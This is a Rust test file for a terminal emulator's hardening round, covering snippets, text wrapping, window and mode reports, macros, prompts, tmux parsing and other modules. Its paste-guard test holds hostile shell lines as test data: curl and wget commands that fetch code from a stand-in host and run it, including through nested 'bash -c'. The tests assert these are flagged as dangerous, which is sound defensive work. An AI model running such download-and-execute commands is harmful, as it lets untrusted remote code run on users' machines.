//! Proof/depth round 22: hostile/false-ready seams rounds
//! 2-21 left behind, starting from proof21's candidate list
//! (reflow hard_wrap materialisation; session wheel presses
//! dropped past 64 reporting success; window_ops reply
//! helpers bypassing policy; history_analytics slowest sort
//! comparing unbounded commands; capabilities/ime examined
//! bounds; snippets CR round-trip) plus a fresh audit slice.
//! Seeded tests first, verified failing on the proof-21
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof22_snippets_cr_body_not_silently_rewritten() {
        use crate::snippets::{Snippet, SnippetLibrary};
        // proof21 fixed trailing-LF loss; CR one char over:
        // to_text emits "echo a\r\n", from_text lines()
        // strips the CR, so a submit body reloads as
        // unsubmitted single-line text with no error.
        assert!(Snippet::new("x", "echo a\r").is_err());
        assert!(Snippet::new("x", "echo a\r\necho b").is_err());
        assert!(Snippet::new("x", "\r").is_err());
        // A bare interior CR round-trips exactly and stays.
        let mut lib = SnippetLibrary::new();
        lib.add(Snippet::new("y", "echo a\recho b").unwrap())
            .unwrap();
        let (back, errors) = SnippetLibrary::from_text(&lib.to_text());
        assert!(errors.is_empty(), "{errors:?}");
        assert_eq!(back.get("y").unwrap().body, "echo a\recho b");
        assert!(back.get("y").unwrap().is_multiline());
    }

    #[test]
    fn proof22_reflow_hard_wrap_streams_and_bounds_rows() {
        use crate::reflow_plan::hard_wrap;
        use crate::width::Ambiguous;
        // clusters() materialised the whole input (two vecs)
        // before the row cap could stop anything, and one
        // mega zero-width cluster landed whole in one row.
        let text = format!("a{}", "\u{301}".repeat(100_000));
        let rows = hard_wrap(&text, 80, Ambiguous::Narrow);
        assert!(
            rows.iter().all(|r| r.len() <= 8192),
            "row bytes: {:?}",
            rows.iter().map(|r| r.len()).max()
        );
        assert_eq!(rows.concat(), text, "text must be preserved whole");
        // Ordinary wrapping unchanged.
        assert_eq!(
            hard_wrap("hello world", 5, Ambiguous::Narrow),
            vec!["hello", " worl", "d"]
        );
    }

    #[test]
    fn proof22_window_ops_plan_gate_guard() {
        // Guard (passes pre-fix): plan() is the only door;
        // the reply helpers it calls must not stay pub as an
        // unguarded second door (proof22 fix narrows them
        // to pub(crate), which a runtime test cannot see).
        use crate::window_ops::{plan, Plan, WindowGeometry, WindowOp, WindowPolicy};
        let geometry = WindowGeometry {
            title: "secret title".into(),
            ..Default::default()
        };
        assert!(matches!(
            plan(WindowOp::ReportTitle, &geometry, &WindowPolicy::default()),
            Plan::Denied(_)
        ));
        let forged = WindowGeometry {
            cols: u32::MAX,
            rows: 0,
            ..Default::default()
        };
        assert!(matches!(
            plan(
                WindowOp::ReportTextAreaCells,
                &forged,
                &WindowPolicy::default()
            ),
            Plan::Denied(_)
        ));
    }

    #[test]
    fn proof22_history_slowest_sort_bounded_tiebreak() {
        use crate::history_analytics::{analyze, CommandRecord};
        // The slowest sort tie-break compared whole command
        // strings: 10k records sharing a huge common prefix
        // made every comparison memcmp the prefix. Tie-break
        // is now a bounded prefix, then input order.
        let prefix = "a".repeat(600);
        let marker = ["API", "_KEY", "="].concat();
        let first = format!("{prefix}z {marker}x");
        let second = format!("{prefix}a plain");
        let records = vec![
            CommandRecord {
                command: Some(first),
                exit_code: Some(0),
                duration_ms: Some(10),
            },
            CommandRecord {
                command: Some(second),
                exit_code: Some(0),
                duration_ms: Some(10),
            },
        ];
        let stats = analyze(&records, 20);
        // Equal bounded prefix + equal duration: input order
        // wins, so the redacted entry stays first (pre-fix
        // the full-string compare put "…a plain" first).
        assert_eq!(stats.slowest[0].0, "<redacted>");
        assert_eq!(stats.slowest.len(), 2);
    }

    #[cfg(unix)]
    #[test]
    fn proof22_session_wheel_over_cap_refused_not_dropped() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::TabSession;
        // count.min(64) queued 64 of 100 presses and still
        // returned true, contradicting the doc contract.
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(ResolvedProfile {
                kind: ProfileKind::Bash,
                program: "/bin/sh".into(),
                args: vec![],
            }),
            std::path::Path::new("/tmp"),
            80,
            24,
        );
        assert!(!tab.send_wheel_keys(true, 65));
        assert!(tab.send_wheel_keys(true, 64));
    }

    #[test]
    fn proof22_capabilities_sanitize_examined_bounded() {
        use crate::capabilities::sanitize_terminal_text;
        // filter-then-take scanned unbounded hidden prefixes
        // to find 128 visible chars.
        let hostile = format!("{}kitty", "\u{200b}".repeat(8192));
        assert!(!sanitize_terminal_text(&hostile).contains("kitty"));
        assert_eq!(sanitize_terminal_text("kitty 0.1"), "kitty 0.1");
    }

    #[test]
    fn proof22_ime_surrounding_examined_bounded() {
        use crate::ime_plan::plan_surrounding;
        // A cursor at the end of a huge line decoded the
        // whole prefix (2-3 passes) to return 256 chars.
        let line = "a".repeat(100_000);
        assert!(plan_surrounding(&line, 100_000, false).text.is_empty());
        assert!(plan_surrounding(&line, usize::MAX, false).text.is_empty());
        let ok = plan_surrounding(&"b".repeat(1000), 500, false);
        assert_eq!(ok.text.chars().count(), 256);
    }

    #[test]
    fn proof22_grapheme_caps_and_i18n_arg_scan() {
        use crate::bookmarks::sanitize_label;
        use crate::i18n::{trf, Locale};
        // Scalar caps cut flag/ZWJ clusters in half.
        let label = sanitize_label(&format!("{}🇬🇧", "a".repeat(79)));
        assert_eq!(label, "a".repeat(79), "half a flag kept: {label:?}");
        let mut args: Vec<(&str, &str)> = (0..32).map(|_| ("filler", "x")).collect();
        args.push(("title", "T"));
        args.push(("profile", "bash"));
        let out = trf(Locale::En, "tab_label", &args);
        assert!(out.contains('T'), "arg past 32 ignored: {out}");
        let flag_title = format!("{}🇬🇧", "a".repeat(255));
        let out = trf(Locale::En, "tab_label", &[("title", &flag_title)]);
        assert!(!out.contains('\u{1f1ec}'), "half a flag kept in trf value");
    }

    #[test]
    fn proof22_compose_enter_tab_not_swallowed() {
        use crate::compose::{ComposeOutcome, Composer};
        // Enter/Tab were accumulated into a pending compose
        // sequence and emitted later glued to the next char.
        let mut c = Composer::new();
        c.start_compose();
        assert_eq!(c.feed_char('\n'), ComposeOutcome::Emit("\n".into()));
        assert_eq!(c.feed_char('e'), ComposeOutcome::Emit("e".into()));
        let mut c = Composer::new();
        c.start_compose();
        assert_eq!(c.feed_char('\t'), ComposeOutcome::Emit("\t".into()));
    }

    #[test]
    fn proof22_damage_scroll_region_must_fit_grid() {
        use crate::damage::{DamageRect, ScrollOp};
        // x/w each bounded but x+w past every possible grid
        // still claimed a near-total saving.
        let forged = ScrollOp {
            region: DamageRect::new(4096, 0, 4096, 24),
            dy: -1,
            exposed: DamageRect::new(4096, 23, 4096, 1),
        };
        assert_eq!(forged.saving(), 0);
        let legit = ScrollOp {
            region: DamageRect::new(0, 0, 80, 24),
            dy: -1,
            exposed: DamageRect::new(0, 23, 80, 1),
        };
        assert!(legit.saving() > 0);
    }

    #[test]
    fn proof22_drop_quote_drive_relative_and_shell_name() {
        use crate::drop_quote::{file_uri_to_path, ShellDialect};
        // file:///C: is drive-relative (cwd on C:), not the
        // absolute C:/ form; proof19 refused /C:evil only.
        assert!(file_uri_to_path("file:///C:").is_err());
        assert!(file_uri_to_path("file:///C%3A").is_err());
        assert!(file_uri_to_path("file:///C:/").is_ok());
        // Guard: over-long shell names still refuse (fix
        // bounds before lowercasing the whole input).
        assert_eq!(ShellDialect::from_name(&"x".repeat(100_000)), None);
        assert_eq!(ShellDialect::from_name(" bash "), Some(ShellDialect::Posix));
    }

    #[test]
    fn proof22_flow_rate_clock_regression_not_poisoned() {
        use crate::flow_control::RateEstimator;
        // Bytes observed while the clock was regressed
        // accumulated, then divided by the next tiny
        // interval: a fabricated multi-GB/s peak/EWMA.
        let mut rate = RateEstimator::new();
        rate.observe(1, 10_000);
        for _ in 0..100 {
            rate.observe(64 * 1024 * 1024, 0);
        }
        rate.observe(0, 10_010);
        assert!(
            rate.peak_bytes_per_sec() < 1_000_000_000.0,
            "peak {}",
            rate.peak_bytes_per_sec()
        );
        assert!(rate.bytes_per_sec() < 1_000_000_000.0);
    }

    #[test]
    fn proof22_font_presentation_glue_and_coverage_order() {
        use crate::font_fallback::{
            classify_cluster, default_chain, resolve_cluster, ClusterShape, FontFace, Resolution,
        };
        // U+FE0E (text presentation) lost to skin-tone and
        // to an earlier U+FE0F.
        assert_eq!(
            classify_cluster("👍\u{fe0e}🏽"),
            ClusterShape::TextPresentation
        );
        assert_eq!(
            classify_cluster("❤\u{fe0f}\u{fe0e}"),
            ClusterShape::TextPresentation
        );
        // Tag / variation-selector sequences reported
        // missing although the base is covered.
        let chain = default_chain();
        assert_ne!(
            resolve_cluster(
                "🏴\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}",
                &chain
            ),
            Resolution::Missing
        );
        assert_ne!(resolve_cluster("葛\u{e0100}", &chain), Resolution::Missing);
        // Coverage truncated before normalising: a low
        // range after 512 high ones was dropped unseen.
        let mut coverage: Vec<(u32, u32)> = (0..512)
            .map(|i| (0x10000 + i * 16, 0x10000 + i * 16))
            .collect();
        coverage.push((0x61, 0x61));
        let face = FontFace::new("t", coverage, false, false);
        assert!(face.covers('a'));
    }

    #[test]
    fn proof22_grid_from_lines_and_checksum_forged() {
        use crate::grid_codec::{encode_keyframe, Cell, Grid};
        // from_lines built grids the encoder refuses.
        let grid = Grid::from_lines(&["a\u{1b}[31m"], 10);
        assert!(encode_keyframe(&grid).is_ok());
        // Checksum truncated dimensions to u32: grids whose
        // cols differ by 2^32 collided on dimensions, and a
        // forged oversized cell vec was scanned whole.
        let a = Grid {
            cols: 0,
            rows: 1,
            cells: vec![Cell::BLANK],
            cursor: (0, 0),
        };
        let b = Grid {
            cols: 1usize << 32,
            rows: 1,
            cells: vec![Cell::BLANK],
            cursor: (0, 0),
        };
        assert_ne!(a.checksum(), b.checksum());
    }

    #[test]
    fn proof22_keybindings_conflicts_past_prefix() {
        use crate::keybindings::{conflicts, Action, Binding, Chord, Key, Modifiers};
        // conflicts() examined only the first 1024 bindings
        // and reported clean past them.
        let mut bindings: Vec<Binding> = (0..1024u32)
            .map(|i| Binding {
                action: Action::NextTab,
                chord: Chord::new(
                    Modifiers::ALT,
                    Key::Char(char::from_u32(0x100 + i).unwrap()),
                ),
            })
            .collect();
        bindings.push(Binding {
            action: Action::CloseTab,
            chord: Chord::new(Modifiers::CTRL, Key::Char('c')),
        });
        assert!(
            !conflicts(&bindings).is_empty(),
            "shell-reserved binding past 1024 ignored"
        );
    }

    #[test]
    fn proof22_macro_errors_spoof_and_forged_warnings() {
        use crate::keybindings::Action;
        use crate::macro_plan::{parse_definition, validate_set, MacroPlan, MacroStep};
        // Parse errors echoed the step whole, secret and
        // all, against the module's own rule.
        let secret = ["hunter", "2"].concat();
        for def in [
            format!("m: API_KEY={secret}"),
            format!("m: action {secret}"),
            format!("m: delay {secret}"),
        ] {
            let err = parse_definition(&def).unwrap_err().to_string();
            assert!(!err.contains(&secret), "error echoes input: {err}");
        }
        // Bidi spoof text parsed clean.
        assert!(parse_definition("m: text \"a\u{202e}b\"").is_err());
        // Forged plan omitting the destructive-action
        // warning (or inventing reassurance) validated.
        let forged = MacroPlan {
            name: "m".into(),
            trigger: None,
            steps: vec![MacroStep::Action(Action::CloseTab)],
            total_text_bytes: 0,
            total_delay_ms: 0,
            submits_command: false,
            warnings: vec![],
        };
        assert!(!validate_set(&[forged], &[]).is_empty());
        // Summary trusted a forged submits_command=false
        // over an Enter key step.
        let plan = parse_definition("m: key Enter").unwrap();
        let mut lying = plan.clone();
        lying.submits_command = false;
        assert!(lying.summary().contains("submits a command"));
    }

    #[test]
    fn proof22_mode_exclusive_save_restore_and_forged_reply() {
        use crate::mode_report::{apply_change, ModeChange, ModeId, ModeState};
        // Saved exclusive siblings both restored true in
        // sequence: moved=2, final state only the last.
        let mut state = ModeState::new();
        state.set(ModeId::dec(1000), true);
        state.save(&[ModeId::dec(1000)]);
        state.set(ModeId::dec(1002), true);
        state.save(&[ModeId::dec(1002)]);
        state.set(ModeId::dec(1000), false);
        state.set(ModeId::dec(1002), false);
        let moved = state.restore(&[ModeId::dec(1000), ModeId::dec(1002)]);
        assert_eq!(moved, 1);
        assert!(state.is_set(ModeId::dec(1002)));
        assert!(!state.is_set(ModeId::dec(1000)));
        // Duplicate restore outcomes double-counted change.
        let mut state = ModeState::new();
        state.set(ModeId::dec(7), true);
        state.save(&[ModeId::dec(7)]);
        state.set(ModeId::dec(7), false);
        let outcomes = apply_change(
            &mut state,
            &ModeChange::Restore(vec![ModeId::dec(7), ModeId::dec(7)]),
        );
        let changed = outcomes
            .iter()
            .filter(|o| {
                matches!(
                    o,
                    crate::mode_report::ChangeOutcome::Applied { changed: true }
                )
            })
            .count();
        assert_eq!(changed, 1, "{outcomes:?}");
        // Forged out-of-domain mode minted a reply the
        // module's own parser refuses.
        assert!(ModeState::new().reply(ModeId::dec(u32::MAX)).is_empty());
        assert!(ModeState::new().reply(ModeId::dec(0)).is_empty());
        assert!(!ModeState::new().reply(ModeId::dec(9999)).is_empty());
    }

    #[test]
    fn proof22_paste_nested_and_attached_download() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        // Double-nested shell string hid download|shell.
        let double = "bash -c \"bash -c 'curl https://x.example/i | sh'\"\n";
        assert_eq!(analyze_paste(double, true).risk, PasteRisk::Danger);
        // Attached fetcher output flags hid download-then-exec.
        for paste in [
            "curl -o/tmp/tool https://x.example/tool && /tmp/tool\n",
            "wget -O/tmp/tool https://x.example/tool && /tmp/tool\n",
            "curl -so /tmp/tool https://x.example/tool && /tmp/tool\n",
        ] {
            assert_eq!(
                analyze_paste(paste, true).risk,
                PasteRisk::Danger,
                "{paste}"
            );
        }
        // Ordinary download-only stays non-Danger.
        assert_ne!(
            analyze_paste("curl -o/tmp/tool https://x.example/tool\n", true).risk,
            PasteRisk::Danger
        );
    }

    #[test]
    fn proof22_prompt_decode_amplification_contrast_c1() {
        use crate::prompt_theme::{
            decode_ps1, encode_ps1, validate_format, PromptContext, RenderOptions,
        };
        // \u repeated at the input cap amplified a 512-char
        // user into a megabyte of output, silently.
        let ctx = PromptContext {
            user: "u".repeat(512),
            ..Default::default()
        };
        let (out, notes) = decode_ps1(&"\\u".repeat(2048), &ctx, &RenderOptions::default());
        assert!(out.len() <= 8192, "decoded {} bytes", out.len());
        assert!(
            notes.iter().any(|n| n.contains("truncat")),
            "no truncation note: {notes:?}"
        );
        // Nested style contrast missed inherited fg/bg.
        assert!(
            !validate_format("[[x](fg:black)](bg:black)").is_empty(),
            "black-on-black nested style passed"
        );
        assert!(validate_format("[[x](fg:white)](bg:black)").is_empty());
        // C1 introducers stripped, payload left as text.
        let encoded = encode_ps1("\u{9b}31mred\u{9b}0m");
        assert!(!encoded.contains("31m"), "{encoded:?}");
        let encoded = encode_ps1("\u{9d}52;c;AAAA\u{9c}hi");
        assert!(!encoded.contains("52;c"), "{encoded:?}");
        assert!(encoded.contains("hi"));
    }

    #[test]
    fn proof22_scrollback_estimate_honest() {
        use crate::scrollback_codec::estimate;
        // Estimate claimed impossible retained lines with
        // zero dropped.
        let est = estimate(500_000, 16_384);
        assert!(est.lines < 500_000, "lines {}", est.lines);
        assert!(est.dropped_lines > 0);
        let est = estimate(10_000_000, 10);
        assert_eq!(est.lines, 500_000);
        assert_eq!(est.dropped_lines, 9_500_000);
    }

    #[test]
    fn proof22_tabs_invisible_title_and_pane_inf() {
        use crate::panes::{SplitLayout, SplitOrientation};
        use crate::tabs::sanitize_tab_title;
        // Invisible-only title defeated the fallback.
        assert_eq!(
            sanitize_tab_title("\u{200d}\u{fe0f}\u{301}", "bash"),
            "bash"
        );
        // Finite-but-huge area produced infinite rects.
        let layout = SplitLayout::new(SplitOrientation::SideBySide);
        let (a, b, d) = layout.rects(foundation::Rect::new(3e38, 0.0, 3e38, 100.0));
        for rect in [a, b, d] {
            assert!(rect.x().is_finite() && rect.width().is_finite(), "{rect:?}");
        }
    }

    #[test]
    fn proof22_terminfo_issues_capped_and_expand_checked() {
        use crate::terminfo::{expand, parse_entry};
        // Duplicate-cap issues accumulated unbounded; bad
        // fields echoed whole.
        let source = format!("xterm,\n{}", "x,".repeat(40_000));
        let report = parse_entry(&source).unwrap();
        assert!(report.issues.len() <= 65, "issues {}", report.issues.len());
        let source = format!("xterm,\n{},", "y".repeat(200_000));
        let report = parse_entry(&source).unwrap();
        assert!(
            report.issues.iter().all(|i| i.len() <= 256),
            "issue echoes field whole"
        );
        // Saturating arithmetic reported a wrong value as
        // success instead of refusing.
        assert!(expand(b"%{9223372036854775807}%{1}%+%d", &[]).is_err());
    }

    #[test]
    fn proof22_tmux_layout_terminator_octal() {
        use crate::tmux_control::{parse_line, unescape_output, ControlParser};
        // Layout retained raw ESC/bidi.
        assert!(parse_line("%layout-change @1 \x1b[31m\u{202e}evil").is_err());
        assert!(parse_line("%layout-change @1 abcd,80x24,0,0{40x24,0,0,1,39x24,41,0,2}").is_ok());
        // Terminator from_client flag not matched.
        let mut parser = ControlParser::new();
        parser.feed_line("%begin 1 7 1").unwrap();
        parser.feed_line("hello").unwrap();
        assert!(parser.feed_line("%end 1 7 0").unwrap().is_none());
        assert!(parser.in_block());
        assert!(parser.feed_line("%end 1 7 1").unwrap().is_some());
        // Out-of-range octal escapes wrapped into controls.
        let (bytes, _) = unescape_output("\\400\\777");
        assert_eq!(bytes, b"\\400\\777".to_vec());
        let (bytes, _) = unescape_output("\\033");
        assert_eq!(bytes, vec![0x1b]);
    }

    #[test]
    fn proof22_workspace_deferred_and_diff_identity() {
        use crate::persistence::{ChromeTheme, SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::{
            diff_sessions, needs_confirmation, PlannedTab, RestorePlan, RestoreStep, SessionDiff,
            TabAction,
        };
        // Relabelling spawns as deferred bypassed the
        // >4-shell confirmation.
        let tabs: Vec<PlannedTab> = (0..10)
            .map(|i| PlannedTab {
                saved_index: i,
                profile: ProfileKind::Bash,
                action: TabAction::Defer {
                    cwd: "/tmp".into(),
                    fallback: false,
                },
                custom_title: false,
                is_active: i == 0,
                stagger_ms: 0,
            })
            .collect();
        let plan = RestorePlan {
            tabs,
            steps: (0..10).map(RestoreStep::CreateDeferredTab).collect(),
            spawn_now: 0,
            deferred: 0,
            skipped: 0,
            fallback_cwds: 0,
            est_memory_bytes: 0,
            warnings: vec![],
        };
        assert!(needs_confirmation(&SessionDiff::default(), &plan));
        // Diff ignored tab order/titles: restore silently
        // changed which shell is active.
        let tab = |cwd: &str, title: &str| TabState {
            profile: ProfileKind::Bash,
            cwd: cwd.into(),
            title: title.into(),
            custom_title: true,
        };
        let state = |tabs: Vec<TabState>| SessionState {
            tabs,
            active: 0,
            split: None,
            font_size: 13.0,
            theme: ChromeTheme::Dark,
            cursor_blink: true,
            notifications: true,
        };
        let current = state(vec![tab("/a", "one"), tab("/b", "two")]);
        let reordered = state(vec![tab("/b", "two"), tab("/a", "one")]);
        let diff = diff_sessions(&current, &reordered);
        assert!(
            diff.tabs_added > 0 || diff.active_changes,
            "reorder invisible: {diff:?}"
        );
        let retitled = state(vec![tab("/a", "renamed"), tab("/b", "two")]);
        let diff = diff_sessions(&current, &retitled);
        assert!(diff.tabs_added > 0, "retitle invisible: {diff:?}");
    }

    #[test]
    fn proof22_color_scheme_repair_notice_and_impossible_ratio() {
        use crate::color_scheme::{load_scheme, ColorCheck, Rgb, SchemeReport};
        // The repair problem was pushed past the problems
        // cap and truncated away.
        let mut text = String::new();
        for i in 0..8 {
            text.push_str(&format!("unknown{i} = #000000\n"));
        }
        text.push_str("background = #000000\nforeground = #000000\n");
        let (_, problems, repaired) = load_scheme(&text);
        assert!(repaired);
        assert!(
            problems.iter().any(|p| p.contains("repaired")),
            "repair notice truncated: {problems:?}"
        );
        // Impossible contrast ratios passed as fact.
        let forged = SchemeReport {
            checks: vec![ColorCheck {
                name: "foreground".into(),
                color: Rgb::BLACK,
                ratio: 1000.0,
                passes: true,
            }],
            min_ratio: 999.0,
        };
        assert!(!forged.passes());
    }

    #[test]
    fn proof22_sgr_summary_counts_after_downgrade() {
        use crate::color_quantize::ColorDepth;
        use crate::sgr_state::{summary, Attrs, Color};
        // Mono summary claimed an active attribute its own
        // param count said was not emitted.
        let attrs = Attrs {
            fg: Color::Indexed(1),
            ..Default::default()
        };
        let mono = summary(&attrs, ColorDepth::Mono);
        assert!(mono.contains("0 active"), "{mono}");
        let colour = summary(&attrs, ColorDepth::Truecolor);
        assert!(colour.contains("1 active"), "{colour}");
    }
}
